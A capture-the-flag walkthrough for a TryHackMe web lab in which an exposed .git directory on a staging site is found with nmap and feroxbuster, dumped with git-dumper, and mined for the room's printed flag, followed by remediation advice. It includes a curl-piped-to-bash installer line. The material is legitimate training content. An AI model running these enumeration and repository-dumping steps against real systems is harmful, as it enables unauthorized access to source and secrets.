# TryHackMe — Room 404 Walkthrough

> **Scope Notice:** **Room 404** (TryHackMe *Hacker Holidays 2026: The Byte Lotus Hotel — Day 2*) is a **Web / Information Disclosure** challenge whose sole objective is discovering an exposed `.git` repository on port `8080` and recovering the staging flag (`THM{byt3_l0tus_n3v3r_f0rg3ts}`). Unlike Boot-to-Root machines, this room does **not** expose credentials or an intended privilege-escalation path to obtain `root` access on the target host (`10.48.139.10`). See [Post-Exploitation & Root Access Assessment](#phase-5-post-exploitation-loot-analysis--flag-capture) for details.

---

## Table of Contents

- [Target & Lab Environment](#target--lab-environment)
- [Penetration Testing Methodology](#penetration-testing-methodology)
- [Phase 1: Reconnaissance & Service Enumeration](#phase-1-reconnaissance--service-enumeration)
- [Phase 2: Web Inspection & Directory Enumeration](#phase-2-web-inspection--directory-enumeration)
- [Phase 3: Vulnerability Analysis (Exposed `.git` Repository)](#phase-3-vulnerability-analysis-exposed-git-repository)
- [Phase 4: Exploitation (Repository Reconstruction with `git-dumper`)](#phase-4-exploitation-repository-reconstruction-with-git-dumper)
- [Phase 5: Post-Exploitation, Loot Analysis & Flag Capture](#phase-5-post-exploitation-loot-analysis--flag-capture)
- [Phase 6: Root Cause & Remediation](#phase-6-root-cause--remediation)

---

## Target & Lab Environment

| Component | Details |
| :--- | :--- |
| **Platform / Room** | TryHackMe — **Room 404** (*Hacker Holidays 2026: The Byte Lotus Hotel*) |
| **Target IP** | `10.48.139.10` (`ip-10-48-139-10.ap-south-1.compute.internal`) |
| **Attacker Machine** | TryHackMe AttackBox (`root@ip-10-48-113-233`) |
| **Tools Used** | `nmap` (`7.94SVN`), Browser, `feroxbuster` (`2.14.0`), `SecLists`, `git-dumper` (`1.0.9`) |
| **Scenario** | *"He booked the quiet room. It's not on the floor plan, not in the brochure, not on any door. But port 8080 is wide open, and the rooms it never lists are the ones worth finding."* |

---

## Penetration Testing Methodology

This assessment follows the structured penetration testing lifecycle so each phase directly informs the next:

1. **Reconnaissance & Scanning** — Identify open TCP ports, running services, software versions, and default script indicators (`nmap`).
2. **Enumeration** — Inspect the live web application manually in a browser, then perform automated content discovery (`feroxbuster`) to uncover unlisted paths and metadata directories.
3. **Vulnerability Analysis** — Evaluate discovered endpoints (`/.git/`) to determine exploitability and potential impact.
4. **Exploitation** — Reconstruct the exposed Git repository locally (`git-dumper`) to recover source code and commit metadata.
5. **Post-Exploitation & Loot Analysis** — Examine all recovered artifacts (`README.md`, `app.js`, `index.html`, `.git/`), extract the target flag, and assess whether further lateral movement or privilege escalation (e.g., via SSH on port `22`) is possible.
6. **Remediation** — Document the root cause and concrete defensive controls to eliminate the exposure.

---

## Phase 1: Reconnaissance & Service Enumeration

### Step 1.1 — Port and Service Discovery with `nmap`

**Why:** Before interacting with any application, we need an accurate map of the target's attack surface—open ports, service banners, software versions, and any quick wins flagged by Nmap's default NSE scripts.

**Commands Executed:**

```bash
mkdir nmap
nmap -sC -sV -oN nmap/initial 10.48.139.10
```

**Command Breakdown:**
- `mkdir nmap` — Creates a dedicated directory to store scan artifacts cleanly for reference during later phases.
- `-sC` — Runs Nmap's default NSE (Nmap Scripting Engine) scripts (such as `ssh-hostkey`, `http-server-header`, and `http-git`).
- `-sV` — Probes open ports to determine service names and exact software versions.
- `-oN nmap/initial` — Saves the scan output in normal human-readable format to `nmap/initial`.

**Evidence (Screenshot & Captured Output):**

![Nmap scan results](images/02-nmap-scan.png)

```text
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-27 09:51 UTC
Nmap scan report for ip-10-48-139-10.ap-south-1.compute.internal (10.48.139.10)
Host is up (0.00024s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 c8:77:a6:72:14:17:4a:44:2b:28:1c:e3:9e:c8:69:de (ECDSA)
|_  256 d0:8f:55:5f:ec:50:a8:a5:cb:a2:03:9c:df:0d:0a:b1 (ED25519)
8080/tcp open  http-proxy Werkzeug/3.0.1 Python/3.12.3
| http-git:
|   10.48.139.10:8080/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|_    Last commit message: initial Byte Lotus guest platform
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 200 OK
|     Server: Werkzeug/3.0.1 Python/3.12.3
|     Date: Fri, 27 Nov 2026 09:51:25 GMT
|     Content-Disposition: inline; filename=index.html
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 2554
|     Last-Modified: Mon, 27 Jul 2026 19:43:44 GMT
|     Cache-Control: no-cache
|_    ETag: "1785181424.0404325-2554-684658429"
```

**Findings & Analysis:**
- **Port `22/tcp` (SSH):** Running `OpenSSH 9.6p1 Ubuntu 3ubuntu13.16` (indicating an Ubuntu 24.04 host). SSH requires valid credentials or a private key, so it cannot be exploited yet—we note it as a potential post-exploitation vector if credentials are uncovered later.
- **Port `8080/tcp` (HTTP):** Running `Werkzeug/3.0.1 Python/3.12.3`, a Python WSGI development/utility server serving static/application files (`index.html`, `2554` bytes). Because Werkzeug is being used directly without a hardened reverse proxy (e.g., Nginx/Apache denying dotfiles), hidden files in the web root may be served directly.
- **Critical NSE Indicator (`http-git`):** Nmap's `http-git` script automatically detected an exposed Git repository at `http://10.48.139.10:8080/.git/` with the commit message `"initial Byte Lotus guest platform"`. This becomes our primary enumeration and exploitation target.

---

## Phase 2: Web Inspection & Directory Enumeration

### Step 2.1 — Manual Web Application Inspection

**Why:** Before running automated brute-forcers, standard web methodology requires inspecting the visible application to understand its purpose, technology stack, links, and any client-side clues.

**Procedure:** Navigated to `http://10.48.139.10:8080` in the browser.

**Evidence:**

![Byte Lotus website](images/03-website.png)

**Findings & Analysis:**
- The page (`Byte Lotus — Stay Noticed`) presents a luxury hotel landing page for **Byte Lotus Hospitality Group** with top navigation links (`ROOMS`, `THE APP`, `CONCIERGE`, `STAY`) and a `RESERVE A STAY` button.
- Importantly, the bottom-right footer reads **`guest experience platform · build staging`**, confirming this is a **staging build** rather than a hardened production deployment—consistent with developers accidentally shipping internal/version-control files.
- None of the visible UI elements reveal sensitive data or flags directly, so we proceed to automated directory and file enumeration to check what else is served from the web root alongside `/.git/`.

---

### Step 2.2 — Installing `feroxbuster` and Locating a Wordlist

**Why:** Even though Nmap's `http-git` script flagged `/.git/`, thorough enumeration verifies whether other hidden paths, admin panels, backup files, or API endpoints exist on port `8080`. We install `feroxbuster` (a fast, recursive Rust-based content discovery tool) and locate the `SecLists` `common.txt` wordlist.

**Commands Executed:**

```bash
curl -sL https://raw.githubusercontent.com/epi052/feroxbuster/main/install-nix.sh | bash
find / -iname "common.txt" 2>/dev/null
```

**Command Breakdown:**
- `curl -sL ... | bash` — Silently fetches (`-s`) and follows redirects (`-L`) for the official `feroxbuster` Linux installer script and executes it.
- `find / -iname "common.txt" 2>/dev/null` — Searches the local filesystem (case-insensitively) for the `common.txt` directory-enumeration wordlist while suppressing permission-denied noise (`2>/dev/null`).

**Evidence (Screenshot & Captured Output):**

![Installing feroxbuster](images/04-feroxbuster-install.png)

```text
[+] Installing feroxbuster to /root!
[=] Found 64-bit Linux, downloading from https://github.com/epi052/feroxbuster/releases/latest/download/x86_64-linux-feroxbuster.zip
[=] Found Noto Emoji Font, skipping install
[+] Installed feroxbuster
    [-] path: /root/feroxbuster
    [-] version: 2.14.0

/usr/local/share/theHarvester/theHarvester/data/wordlists/general/common.txt
/usr/local/share/pipx/venvs/theharvester/lib/python3.12/site-packages/theHarvester/data/wordlists/general/common.txt
/usr/share/dirb/wordlists/common.txt
/usr/share/wordlists/dirb/common.txt
/usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Findings & Analysis:**
- `feroxbuster` v`2.14.0` was installed directly into `/root/feroxbuster` (which is not in the default `$PATH`, so `/root` must be appended to `$PATH` before invoking `feroxbuster`).
- We selected `/usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt` because `SecLists`'s `common.txt` includes dotfile entries such as `.git/HEAD` that smaller wordlists may omit.

---

### Step 2.3 — Directory & File Brute-Forcing with `feroxbuster`

**Why:** To systematically enumerate hidden paths, configuration files, and dotfiles hosted on `http://10.48.139.10:8080`.

**Commands Executed:**

```bash
export PATH=$PATH:/root
feroxbuster -u http://10.48.139.10:8080 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Command Breakdown:**
- `export PATH=$PATH:/root` — Adds `/root` to the current shell's `PATH` so the newly installed `/root/feroxbuster` binary can be invoked directly.
- `-u http://10.48.139.10:8080` — Specifies the target base URL.
- `-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt` — Specifies the wordlist (`4,657` entries). By default, `feroxbuster` uses 50 threads, follows recursion up to depth 4, and auto-filters wildcard/404-like responses.

**Evidence (Screenshot & Captured Output):**

![Feroxbuster scan results](images/05-feroxbuster-scan.png)

```text
Target Url            http://10.48.139.10:8080/
In-Scope Url          10.48.139.10
Threads               50
Wordlist              /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
Status Codes          All Status Codes
Timeout (secs)        7
Recursion Depth       4

Auto-filtering found 1l 3w 13c-like response and created new filter
200      GET        1l        2w       21c http://10.48.139.10:8080/.git/HEAD
200      GET       52l      218w     2554c http://10.48.139.10:8080/
[####################] - 9s     4657/4657   0s      found:2
```

**Findings & Analysis:**
- `feroxbuster` tested all `4,657` paths in `9` seconds (automatically filtering the server's `13`-byte 404/error responses).
- Only two live endpoints were discovered:
  1. `http://10.48.139.10:8080/` (`200 OK`, `2554` bytes) — the `index.html` landing page.
  2. `http://10.48.139.10:8080/.git/HEAD` (`200 OK`, `21` bytes) — confirms the `.git/HEAD` reference file (typically `ref: refs/heads/main` or `master`) is directly readable over HTTP.
- No other admin panels, login endpoints, or hidden routes were found, confirming that the exposed `.git/` directory is the sole web attack vector.

---

## Phase 3: Vulnerability Analysis (Exposed `.git` Repository)

Before exploiting the finding, we assess what an exposed `/.git/` directory means technically:

- **Vulnerability Class:** Sensitive Data Exposure / Security Misconfiguration (CWE-538: *Insertion of Sensitive Information into Externally-Accessible File or Directory*).
- **Why It Works Here:** Git stores the entire project history—objects (`blobs`, `trees`, `commits`), branch references (`refs/`), logs (`logs/`), and configuration (`config`)—inside `.git/`. Because the Werkzeug server serves the project directory directly without access-control rules blocking hidden dotfiles (`.git*`), any client can download `.git/` metadata and reconstruct the complete source repository locally.
- **Security Impact:** Even if sensitive files, credentials, API keys, or staging notes were deleted in later commits, they remain retrievable from Git's object database and commit history.

---

## Phase 4: Exploitation (Repository Reconstruction with `git-dumper`)

### Step 4.1 — Installing `git-dumper`

**Why:** Manually downloading hundreds of hashed Git object files over HTTP is error-prone. `git-dumper` automates fetching `.git/HEAD`, `refs/`, `logs/`, `objects/`, and packfiles, then checks out the working tree locally.

**Command Executed:**

```bash
pip install git-dumper
```

**Evidence (Screenshot & Captured Output):**

![Installing git-dumper](images/06-git-dumper-install.png)

```text
Collecting git-dumper
  Downloading git_dumper-1.0.9-py3-none-any.whl (9.5 kB)
Collecting requests-pkcs12
  Downloading requests_pkcs12-1.27-py3-none-any.whl (6.1 kB)
...
Collecting dulwich
  Downloading dulwich-0.22.4-cp38-cp38-manylinux_2_17_x86_64.manylinux2014_x86_64.whl (968 kB)
```

**Findings & Analysis:**
- Installed `git-dumper` (`1.0.9`) along with `dulwich` (`0.22.4`, a pure-Python Git implementation used to parse Git objects and reconstruct the repository) into the AttackBox's Python 3.8 environment.

---

### Step 4.2 — Dumping the Exposed `.git` Repository

**Why:** Use `git-dumper` against `http://10.48.139.10:8080/.git` to download all accessible Git metadata and reconstruct the project files into a local directory (`loot/`).

**Commands Executed:**

```bash
pip install --upgrade pip
git-dumper http://10.48.139.10:8080/.git loot
```

**Command Breakdown:**
- `pip install --upgrade pip` — Upgrades `pip` from `23.0.1` to `25.0.1` before running the tool.
- `git-dumper http://10.48.139.10:8080/.git loot` — Targets the exposed `.git` URL and writes the reconstructed repository and checked-out files into `./loot`.

**Evidence (Screenshot & Captured Output):**

![Running git-dumper](images/07-git-dumper-run.png)

```text
[-] Testing http://10.48.139.10:8080/.git/HEAD [200]
[-] Testing http://10.48.139.10:8080/.git/ [200]
[-] Fetching .git recursively
[-] Fetching http://10.48.139.10:8080/.git/ [200]
[-] Fetching http://10.48.139.10:8080/.git/.gitignore [404]
[-] http://10.48.139.10:8080/.git/.gitignore responded with status code 404
[-] Fetching http://10.48.139.10:8080/.git/HEAD [200]
[-] Fetching http://10.48.139.10:8080/.git/description [200]
[-] Fetching http://10.48.139.10:8080/.git/COMMIT_EDITMSG [200]
[-] Fetching http://10.48.139.10:8080/.git/branches/ [200]
[-] Fetching http://10.48.139.10:8080/.git/objects/ [200]
[-] Fetching http://10.48.139.10:8080/.git/logs/ [200]
[-] Fetching http://10.48.139.10:8080/.git/config [200]
```

**Findings & Analysis:**
- Both `/.git/HEAD` and `/.git/` returned `HTTP 200 OK` (with directory listing enabled on `/.git/`), allowing `git-dumper` to recursively download `description`, `COMMIT_EDITMSG`, `branches/`, `objects/`, `logs/`, and `config`.
- Note that `/.git/.gitignore` returned `404`, indicating no ignore rules were configured inside `.git` to filter sensitive staging artifacts.
- Once all objects were retrieved, `git-dumper` reconstructed the working directory inside `loot/`.

---

## Phase 5: Post-Exploitation, Loot Analysis & Flag Capture

### Step 5.1 — Enumerating the Recovered Repository Contents

**Why:** After reconstructing a repository, we list all files (including hidden dotfiles) inside `loot/` to identify non-public source files, developer documentation, configuration files, or secrets that were not linked on the live website.

**Command Executed:**

```bash
ls -la loot
```

**Evidence (Screenshot & Captured Output):**

![Loot folder contents](images/08-loot-folder.png)

```text
total 24
drwxr-xr-x  3 root root 4096 Nov 27 10:09 .
drwx------ 48 root root 4096 Nov 27 10:09 ..
drwxr-xr-x  7 root root 4096 Nov 27 10:09 .git
-rw-r--r--  1 root root  238 Nov 27 10:09 README.md
-rw-r--r--  1 root root  263 Nov 27 10:09 app.js
-rw-r--r--  1 root root 2554 Nov 27 10:09 index.html
```

**Findings & Analysis:**
- `index.html` (`2,554` bytes) matches the exact `Content-Length: 2554` observed during the Phase 1 Nmap HTTP fingerprint, confirming we recovered the live web root's source repository.
- In addition to `index.html` and `app.js` (`263` bytes), the repository contains an unlisted **`README.md` (`238` bytes)** and the full **`.git/`** history directory. Because `README.md` files frequently hold internal setup notes or staging secrets, we inspect it first.

---

### Step 5.2 — Extracting the Flag from `loot/README.md`

**Why:** Inspect the recovered internal `README.md` to check for staging notes, credentials, or the challenge flag.

**Command Executed:**

```bash
cat loot/README.md
```

**Evidence (Screenshot & Captured Output):**

![Flag found](images/09-flag-found.png)

```text
# Byte Lotus – Guest Experience Platform

Internal staging repository for the guest app and concierge personalization service. Do not deploy this folder to production.

Staging flag (remove before launch): THM{byt3_l0tus_n3v3r_f0rg3ts}
```

**Findings & Analysis:**
- The recovered `README.md` explicitly warns *"Do not deploy this folder to production"* and leaks the staging flag directly inside the repository:

```text
THM{byt3_l0tus_n3v3r_f0rg3ts}
```

### Post-Exploitation & Root Access Assessment

- **Target Objective Status:** Room 404's single challenge flag (`THM{byt3_l0tus_n3v3r_f0rg3ts}`) has been recovered via `.git` exposure.
- **Root / Privilege Escalation Scope:** While Nmap detected OpenSSH on `22/tcp`, this challenge is a **web-only information disclosure room** (`Very Easy`). No SSH passwords, private keys, or remote code execution (RCE) vectors exist in the exposed repository or web application to obtain a shell or escalate to `root` on `10.48.139.10`. *(Note: the `root@ip-10-48-113-233` prompt visible in the screenshots is the attacker's TryHackMe AttackBox terminal, not the target machine.)*

---

## Phase 6: Root Cause & Remediation

### Root Cause
1. **Exposed Version Control Metadata:** The `.git` directory was deployed alongside the web application files (`index.html`, `app.js`, `README.md`) to a staging server accessible on port `8080`.
2. **Insecure Web Server Configuration:** Running Python's `Werkzeug/3.0.1` server directly exposed directory listings and dotfiles (`/.git/`) without access controls.
3. **Sensitive Data in Repository:** An internal staging flag/note (`README.md`) was committed to the repository rather than managed outside version control.

### Remediation Recommendations
1. **Remove `.git` from Web Roots / Build Artifacts:** Deploy only compiled/static release artifacts (or use `git archive` / multi-stage Docker builds) so `.git/` never exists on web-facing servers.
2. **Place a Hardened Reverse Proxy in Front of the App:** Do not expose `Werkzeug` directly. Serve the application behind Nginx or Apache and explicitly deny access to dotfiles:
   - **Nginx:**
     ```nginx
     location ~ /\.git {
         deny all;
         return 404;
     }
     ```
   - **Apache (`.htaccess` / VirtualHost):**
     ```apache
     RedirectMatch 404 /\.git
     ```
3. **Use `.gitignore` & Secret Scanning:** Maintain a strict `.gitignore` for internal staging notes and integrate pre-commit hooks or CI/CD secret scanning (e.g., `gitleaks`, `trufflehog`) so secrets are never committed in the first place.
4. **Rotate Exposed Secrets:** Because Git history retains deleted files, if real credentials or API keys had been exposed, simply deleting the file in a new commit is insufficient—all exposed secrets must be rotated immediately.
